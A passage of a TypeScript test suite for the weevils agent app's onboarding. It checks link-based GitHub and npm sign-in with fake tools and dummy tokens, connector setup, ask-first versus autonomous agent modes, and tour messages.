      expect(said).toBe('GitHub is connected.')
      expect(brief).toContain('GitHub is signed in on this machine now (alex)')
      expect(brief).toContain('never mention it')
      // No button, no command for the person, and the generic « GitHub plugged in » line is not added on top.
      expect(texts()).toHaveLength(1)
      expect(texts()[0]).not.toMatch(/\[\[setup:|`/)
      await until(() => fs.existsSync(path.join(gh.bin, 'setup-git')))
    } finally {
      gh.restore()
    }
  })

  it('a sign-in that does not finish says so in one sentence; nothing to do when GitHub is already signed in', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, handoff, texts } = make()
      expect(await s.githubDevice()).toBe('posted')
      fs.writeFileSync(gh.typed, 'expired')
      // (« api user » answers now, but gh itself gave up: the code was never accepted.)
      await until(() => texts().length === 2)
      expect(texts()[1]).toBe('GitHub didn’t sign in (no answer). Tell me when you want to try again.')
      expect(handoff).not.toHaveBeenCalled()
      const done = make({}, state({ github: { installed: true, logged: true, login: 'alex' } }))
      expect(await done.it.githubDevice()).toBe('signed-in')
      expect(done.texts()).toHaveLength(2)
    } finally {
      gh.restore()
    }
  })
})

describe('nothing typed that weevils can get: GitHub and npm sign in by a link', () => {
  const until = async (ok: () => boolean) => {
    for (let i = 0; i < 100 && !ok(); i++) await new Promise((r) => setTimeout(r, 50))
    expect(ok()).toBe(true)
  }
  // A stand-in for npm: its web sign-in prints the address the way npm 10 does, waits for the page to be approved (a
  // file), then leaves its token where npm keeps it.
  function fakeNpm() {
    const bin = fs.mkdtempSync(path.join(os.tmpdir(), 'fake-npm-'))
    const done = path.join(bin, 'approved')
    fs.writeFileSync(path.join(bin, 'npm'), `#!/bin/sh
case "$1" in
  whoami) [ "$(cat "${done}" 2>/dev/null)" = ok ] && echo alex ;;
  login)
    echo "$*" >"${bin}/login-args"
    echo "npm notice Log in on https://registry.npmjs.org/"
    echo "Login at:"
    echo "https://www.npmjs.com/login?next=/login/cli/0a1b2c3d-0000-4000-8000-000000000000"
    echo "Press ENTER to open in the browser..."
    while [ ! -f "${done}" ]; do sleep 0.05; done
    if [ "$(cat "${done}")" = ok ]; then echo "//registry.npmjs.org/:_authToken=npm_fromTheSignIn0123" >>"$HOME/.npmrc"; else echo "npm error the sign-in link expired" >&2; exit 1; fi ;; # gitleaks:allow a fake for the test
  *) exit 1 ;;
esac
`, { mode: 0o755 })
    const before = process.env.PATH
    process.env.PATH = `${bin}${path.delimiter}${before}`
    return { bin, done, restore: () => (process.env.PATH = before) }
  }

  it('« weevils setup npm »: one link, nothing to copy back, and weevils says when it is done', async () => {
    auth.ready = true
    const npm = fakeNpm()
    try {
      const { it: s, texts } = make()
      expect(await s.npmLogin()).toBe('posted')
      expect(texts()).toEqual(['Sign in to npm, just once: open [npm’s sign-in page](https://www.npmjs.com/login?next=/login/cli/0a1b2c3d-0000-4000-8000-000000000000) and approve. Nothing to copy or type: I’ll tell you as soon as it’s done.'])
      expect(fs.readFileSync(path.join(npm.bin, 'login-args'), 'utf8').trim()).toBe('login --auth-type=web --registry=https://registry.npmjs.org/')
      // Asked again while it waits (the link in weevboss's words, /#do=npm): the same sentence, not a second sign-in.
      expect(await s.act('npm')).toBe(true)
      expect(texts()).toHaveLength(1)
      // A token asked for meanwhile is not a field either: it waits for this very sign-in.
      expect(await s.askKey('NPM_TOKEN', 'agent')).toBe('link')
      fs.writeFileSync(npm.done, 'ok')
      await until(() => texts().length === 3)
      expect(texts()[1]).toBe('npm is connected (alex): I can publish your packages.')
      expect(texts()[2]).toBe('npm token saved on this machine (never shown). The agent that asked for it can use it.')
      expect(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')).toContain('NPM_TOKEN=npm_fromTheSignIn0123\n') // gitleaks:allow a fake for the test
      // Signed in already: nothing to open, said once.
      expect(await s.npmLogin()).toBe('signed-in')
    } finally {
      npm.restore()
      fs.rmSync(path.join(process.env.HOME!, '.npmrc'), { force: true })
    }
  })

  it('a sign-in link that died says so, with one link to start again', async () => {
    auth.ready = true
    const npm = fakeNpm()
    try {
      const { it: s, texts } = make()
      expect(await s.npmLogin()).toBe('posted')
      fs.writeFileSync(npm.done, 'expired')
      await until(() => texts().length === 2)
      expect(texts()[1]).toBe('npm didn’t sign in (the sign-in link expired). [Try again](/#do=npm)')
    } finally {
      npm.restore()
    }
  })

  it('the GitHub block is its sign-in link, never a token to create and paste', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, texts } = make()
      // No field opens (false), and what is said is the link.
      expect(await s.ask('github')).toBe(false)
      expect(texts()).toHaveLength(1)
      expect(texts()[0]).toContain('[open GitHub’s page](/#open=')
      expect(texts()[0]).not.toMatch(/token|\[\[setup:/)
      const { FIELDS } = await import('../shared/setup.ts')
      expect(FIELDS.github).toBeUndefined()
    } finally {
      fs.writeFileSync(gh.typed, 'expired')
      gh.restore()
    }
  })

  it('a GitHub token an agent needs: the same link, then the token gh holds is saved under its name', async () => {
    auth.ready = true
    const gh = fakeGh()
    try {
      const { it: s, texts } = make()
      expect(await s.askKey('GITHUB_TOKEN', 'agent')).toBe('link')
      expect(texts()).toHaveLength(1)
      fs.writeFileSync(gh.typed, 'ok')
      await until(() => /^GITHUB_TOKEN=gho_fromGhItself0123456789$/m.test(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')))
      expect(texts()).toContain('GitHub token saved on this machine (never shown). The agent that asked for it can use it.')
      expect(texts().join('\n')).not.toContain('gho_')
    } finally {
      gh.restore()
    }
  })
})

describe('the connector, by talking', () => {
  it('turned on at once and kept on, with the address and the clicks for both chat apps', async () => {
    auth.ready = true
    const connectorOn = vi.fn()
    const { it: s, texts } = make({ connectorOn })
    expect(await s.ask('connector')).toBe(false)
    expect(connectorOn).toHaveBeenCalledTimes(1)
    expect(fs.readFileSync(process.env.WEEVILS_CONFIG!, 'utf8')).toContain('WEEVILS_CONNECTOR=1')
    const said = texts().at(-1)!
    expect(said).toContain('`https://weevils.example.com/mcp`')
    expect(said).toContain('Claude.ai: Settings → Connectors → Add custom connector')
    expect(said).toContain('ChatGPT: Settings → Apps & Connectors')
    expect(said).toContain('access code')
    delete process.env.WEEVILS_CONNECTOR
  })

  it('not reachable over public https: one sentence on what it needs, nothing turned on', async () => {
    auth.ready = true
    const connectorOn = vi.fn()
    const { it: s, texts } = make({ connectorOn }, state({ reach: 'local', https: false, url: 'http://127.0.0.1:4179' }))
    await s.ask('connector')
    expect(connectorOn).not.toHaveBeenCalled()
    expect(texts().at(-1)).toContain('only reach me at a public https address')
  })
})

describe('agents ask before acting: what weevboss’s turn cannot run goes to a session', () => {
  const mac = () => state({ machine: { ...machine, kind: 'laptop' as const, mac: true, os: 'macOS 15.1', sshTarget: 'user@mac' }, reach: 'local', https: false, url: 'http://127.0.0.1:4179', sudo: 'password', pkg: 'brew' })
  it('ask mode: the job opens a session, and weevboss says so in one sentence', async () => {
    auth.ready = true
    const { it: s, handoff, delegate, texts } = make({}, mac())
    await s.ask('reach')
    expect(handoff).not.toHaveBeenCalled()
    expect(delegate).toHaveBeenCalledTimes(1)
    expect((delegate.mock.calls[0] as unknown as string[])[0]).toBe('Make me reachable from anywhere with Tailscale.')
    expect(texts().at(-1)).toBe('I’ve handed it to an agent: it asks for your OK in the app before each step.')
  })

  it('bypass mode: weevboss does it in its own turn', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '0'
    const { it: s, handoff, delegate } = make({}, mac())
    await s.ask('reach')
    expect(delegate).not.toHaveBeenCalled()
    expect(handoff).toHaveBeenCalledTimes(1)
  })
})

describe('the sync said by weevils, then the server offer', () => {
  it('the lines, with their links in the sentence (never a button)', () => {
    const t = withLang('en', () => ({ start: tr(M).syncStart, done: tr(M).syncDone(340), one: tr(M).syncDone(1), offer: tr(M).vpsOffer }))
    expect(t.start).toBe('You’re connected to GitHub and Claude. I’m syncing your conversations so you can pick them up from any machine or subscription.')
    expect(t.done).toBe('[[win]]**Done**: your 340 conversations are yours now, safe on your GitHub. 🎉 Keep your [recovery code](/#do=recovery) somewhere safe: with it, a new machine gets everything back.')
    expect(t.one).toContain('your conversation is yours now')
    expect(t.offer).toContain('I can [set it up now](/#do=server), or [remind you later](/#do=later).')
    for (const x of Object.values(t)) expect(x).not.toMatch(/\[\[setup:/)
  })
  it('the server is offered only to a machine that is not on day and night', () => {
    expect(offersServer({ kind: 'laptop', alwaysOn: false })).toBe(true)
    expect(offersServer({ kind: 'desktop', alwaysOn: null })).toBe(true)
    expect(offersServer({ kind: 'desktop', alwaysOn: true })).toBe(false)
    expect(offersServer({ kind: 'vps', alwaysOn: true })).toBe(false)
    expect(offersServer({ kind: 'server', alwaysOn: null })).toBe(false)
  })
})

// 2026-11-29, a new user's Mac: weevils took an old trace for a sign-in, so no sign-in step; then each reply was Claude
// Code's raw « Not logged in · Please run /login », « /login » typed in the chat did nothing, and the server offer came
// before weevils had answered once. Claude Code itself now says whether it is signed in (server/claude-credentials.ts).
describe('Claude not really signed in', () => {
  const pc = { os: 'mac' as const, mobile: false, standalone: false }
  const laptop = { ...machine, kind: 'laptop' as SetupState['machine']['kind'], mac: true, alwaysOn: false }
  const asked = (handoff: ReturnType<typeof vi.fn>, delegate: ReturnType<typeof vi.fn>) => [...handoff.mock.calls, ...delegate.mock.calls].map((c) => (c as unknown as string[])[0])

  it('the hello: its first screen is the « connect your Claude » step with the sign-in link, nothing else first', async () => {
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false }, machine: laptop }))
    await s.welcome(pc)
    expect(texts().at(-1)).toContain('Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc), accept, then paste the code it shows here.')
    expect(texts().join('\n')).not.toMatch(/€5|recommend a server/)
  })

  it('a turn refused for its login: one plain line, the sign-in link, the message kept and started once signed in', async () => {
    auth.ready = true
    const { it: s, texts, handoff, delegate } = make({}, state({ claude: { installed: true, logged: true }, machine: laptop }))
    await s.welcome(pc)
    // Claude Code refused the turn: the caller noted it (claudeRefused), weevboss says it in plain words.
    auth.ready = false
    const st = state({ claude: { installed: true, logged: false }, machine: laptop })
    vi.spyOn(s, 'detect').mockResolvedValue(st)
    await s.signInLost('claude', 'can you add a system theme to my weevils?')
    expect(texts().slice(-2)).toEqual([
      'Claude isn’t signed in on this computer, so I couldn’t answer you. Sign it in just below: I’ll pick your message up as soon as it’s done.',
      'Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc), accept, then paste the code it shows here.',
    ])
    for (const t of texts()) expect(t).not.toMatch(/Not logged in|run \/login/)
    // The code pasted in the chat: signed in, then the message left unanswered goes to weevboss.
    auth.pending = { url: 'https://claude.ai/oauth/authorize?code=abc' }
    await s.offline('Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123')
    expect(auth.submitted).toEqual(['Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123'])
    expect(texts()).toContain('[[win]]**Claude is connected**: I’m starting what you asked.')
    expect(asked(handoff, delegate)).toEqual(['can you add a system theme to my weevils?'])
  })

  it('a refused turn with no message of theirs (weevboss woke on its own): the line says it could not work, nothing kept', async () => {
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false } }))
    await s.signInLost('claude')
    expect(texts().at(-2)).toBe('Claude isn’t signed in on this computer, so I couldn’t work. Sign it in just below.')
    expect(texts().at(-1)).toContain('[Claude’s sign-in page]')
  })

  it('« /login » typed in the chat: the same sign-in, its link in the chat', async () => {
    expect(['/login', ' /login ', '/LOGIN', '/login\n\n⟦weevils — context⟧'].map(isLoginCommand)).toEqual([true, true, true, true])
    expect(['/login please', 'how do I /login?', '/logout', 'login'].map(isLoginCommand)).toEqual([false, false, false, false])
    const { it: s, texts } = make({}, state({ claude: { installed: true, logged: false } }))
    await s.loginAgain('/login')
    expect(texts().slice(-2)).toEqual(['/login', 'Open [Claude’s sign-in page](https://claude.ai/oauth/authorize?code=abc), accept, then paste the code it shows here.'])
  })

  it('the server offer waits until weevils has done something for them: not on a turn refused, not on old sessions', async () => {
    auth.ready = true
    let worked = false
    const thread = { lastAt: 0, working: false, lastUserAt: 0 }
    const { it: s, texts } = make({ worked: () => worked, devices: () => 2, push: () => 1, thread: () => thread }, state({ github: { installed: true, logged: true }, machine: laptop }))
    await s.welcome(pc)
    // The tour done, GitHub in, the phone and notifications on: next would be the server.
    expect(await s.act('toured')).toBe(true)
    expect(texts().at(-1)).not.toMatch(/€5/)
    const t0 = Date.now()
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 120_000)
    thread.lastUserAt = t0 + 60_000
    await (s as unknown as { watch: () => Promise<void> }).watch()
    expect(texts().join('\n')).not.toMatch(/€5/)
    // weevboss answered for real: now it may come.
    worked = true
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 600_000)
    thread.lastUserAt = t0 + 500_000
    await (s as unknown as { watch: () => Promise<void> }).watch()
    expect(texts().at(-1)).toContain('I recommend a server (about €5/month)')
    vi.restoreAllMocks()
  })
})

// The journey after the hello (server/journey.ts, docs/onboarding.md): the tour, one step at a time when the thread is
// calm, a milestone per step passed with one example to try, then at most one discovery a day through weevboss.
describe('the journey', () => {
  const pc = { os: 'linux' as const, mobile: false, standalone: false }
  type Inner = { watch: () => Promise<void>; p: { firstRun?: { at: number; turns: number }; marks: Record<string, number> } }
  const inner = (s: unknown) => s as Inner

  it('the tour finished: the next step at once, by what it lets them do', async () => {
    auth.ready = true
    const { it: s, texts } = make()
    await s.welcome(pc)
    expect(texts()[1]).toContain('[a one-minute tour](/#do=tour)')
    expect(await s.act('toured')).toBe(true)
    expect(texts().at(-1)).toBe('That’s it, you know your way around. Next step, [connect your GitHub](/#do=github): your conversations are kept there, yours for good, and your agents save your code to it.')
    expect(await s.act('tourskip')).toBe(true)
    expect(texts().at(-1)).toBe('No problem: ask me for the tour anytime.')
  })

  it('one step at a time, to someone here, only once the thread is calm and weevboss idle; two passed by and weevils stops', async () => {
    auth.ready = true
    const thread = { lastAt: Date.now(), working: false, lastUserAt: 0 }
    const { it: s, texts } = make({ thread: () => thread }, state({ github: { installed: true, logged: true } }))
    await s.welcome(pc)
    const n = texts().length
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    const t0 = Date.now()
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 120_000)
    thread.working = true
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    thread.working = false
    // Nobody wrote since the hello: nothing piles up in an empty thread.
    await inner(s).watch()
    expect(texts()).toHaveLength(n)
    // They asked something: the hello offered the tour, GitHub is in, the phone comes next.
    thread.lastUserAt = t0 + 1000
    await inner(s).watch()
    expect(texts().at(-1)).toBe('Next step, [put weevils on your phone](/#do=phone): your agents in your pocket, you answer from anywhere.')
    // The phone passed by, then notifications passed by: weevils says nothing more by itself.
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 300_000)
    await inner(s).watch()
    expect(texts().at(-1)).toMatch(/^Next step, \[put weevils/)
    thread.lastUserAt = t0 + 250_000
    await inner(s).watch()
    expect(texts().at(-1)).toMatch(/^Next step, \[turn on notifications\]\(\/#do=push\)/)
    vi.spyOn(Date, 'now').mockReturnValue(t0 + 500_000)
    thread.lastUserAt = t0 + 450_000
    const before = texts().length
    await inner(s).watch()
    expect(texts()).toHaveLength(before)
    vi.restoreAllMocks()
  })

  it('milestones: the phone (a second device), notifications; each a win with one example to try', async () => {
    auth.ready = true
    let devices = 1
    const { it: s, texts } = make({ devices: () => devices, thread: () => ({ lastAt: Date.now(), working: false }) })
    await s.welcome(pc)
    devices = 2
    await inner(s).watch()
    expect(texts().at(-1)).toBe('[[win]]**weevils is on your phone**: your agents in your pocket, ask and answer from anywhere. Try it: [what are my agents up to?](/#do=try.status)')
    expect(s.messages().at(-1)?.win).toMatchObject({ kind: 'step', id: 'step:phone' })
    await inner(s).watch()
    expect(texts().filter((t) => t.includes('on your phone**'))).toHaveLength(1)
    s.done('push')
    expect(texts().at(-1)).toMatch(/^\[\[win\]\]\*\*Notifications are on\*\*: .*\[ping me when a one-minute job is done\]\(\/#do=try\.ping\)$/)
    s.done('push')
    expect(texts().at(-1)).toBe('Notifications are on for this device.')
  })

  it('an example tapped goes to weevboss as the person’s own request, with its brief; an unknown one does nothing', async () => {
    auth.ready = true
    const { it: s, handoff, delegate } = make()
    await s.welcome(pc)
    expect(await s.act('try.notes')).toBe(true)
    expect(handoff).toHaveBeenCalledWith('Make me a small notes app', expect.stringMatching(/^The user tapped an example to try/))
    expect(delegate).not.toHaveBeenCalled()
    expect(await s.act('try.rmrf')).toBe(false)
  })

  it('from the next day, weevboss’s hidden block may carry one discovery; never on the first day, never once one was given', async () => {
    auth.ready = true
    const { it: s } = make()
    await s.welcome(pc)
    expect(s.contextFor()).not.toContain('one discovery for the user today')
    inner(s).p.firstRun!.at = Date.now() - 30 * 3600_000
    for (const k of Object.keys(inner(s).p.marks)) inner(s).p.marks[k] -= 30 * 3600_000
    expect(s.contextFor()).toContain('one discovery for the user today, at most')
    s.mark('discover:github')
    expect(s.contextFor()).not.toContain('one discovery for the user today')
  })
})

// Agents work on their own by default (server/agent-launch.ts): a new install hears it once, when they can act, with
// « Ask me first » as a link in the sentence (never a button, never a blocking step).
describe('how agents work, said once on a new install', () => {
  const pc = { os: 'linux' as const, mobile: false, standalone: false }
  const AUTONOMY = 'Your agents work on their own, without asking at each command. Rather check first? [Ask me first](/#do=ask).'

  it('ready at the hello: right after it; the link switches every machine to asking, and says so', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '0'
    const askFirst = vi.fn(() => true)
    const { it: s, texts } = make({ askFirst })
    await s.welcome(pc)
    expect(texts()).toHaveLength(3)
    expect(texts()[2]).toBe(AUTONOMY)
    expect(await s.act('ask')).toBe(true)
    expect(askFirst).toHaveBeenCalledTimes(1)
    expect(texts().at(-1)).toBe('Got it: your agents ask before acting, you answer from the app. Change it any time in your factory.')
    expect(withLang('fr', () => tr(M).autonomy)).toBe('Tes agents travaillent seuls, sans te demander à chaque commande. Tu préfères valider avant ? [Me demander d’abord](/#do=ask).')
    for (const l of ['fr', 'en'] as const) expect(withLang(l, () => tr(M).autonomy)).not.toMatch(/\[\[setup:/)
  })

  it('signed in later: after the first milestone, once', async () => {
    delete process.env.WEEVILS_SAFE
    const { it: s, texts } = make({ askFirst: () => true }, state({ claude: { installed: true, logged: false } }))
    await s.welcome(pc)
    expect(texts()).not.toContain(AUTONOMY)
    auth.pending = { url: 'https://claude.ai/oauth/authorize?code=abc' }
    await s.offline('Xy7_aBcDeFgHiJkLmNoPqRsTuV#st4te-123')
    expect(texts().at(-2)).toMatch(/^\[\[win\]\]\*\*Claude is connected\*\*/)
    expect(texts().at(-1)).toBe(AUTONOMY)
    ;(s as unknown as { wonBrain: (n: string, j: boolean) => void }).wonBrain('Claude', false)
    expect(texts().filter((t) => t === AUTONOMY)).toHaveLength(1)
  })

  it('never where agents ask already (an earlier choice, root), nor on a machine that is not the main one', async () => {
    auth.ready = true
    process.env.WEEVILS_SAFE = '1'
    const asking = make({ askFirst: () => true })
    await asking.it.welcome(pc)
    expect(asking.texts()).not.toContain(AUTONOMY)
    process.env.WEEVILS_SAFE = '0'
    const secondary = make({})
    await secondary.it.welcome(pc)
    expect(secondary.texts()).not.toContain(AUTONOMY)
    // The link where it cannot apply (root, another machine): nothing done, nothing said.
    expect(await secondary.it.act('ask')).toBe(false)
    expect(await make({ askFirst: () => false }).it.act('ask')).toBe(false)
  })
})
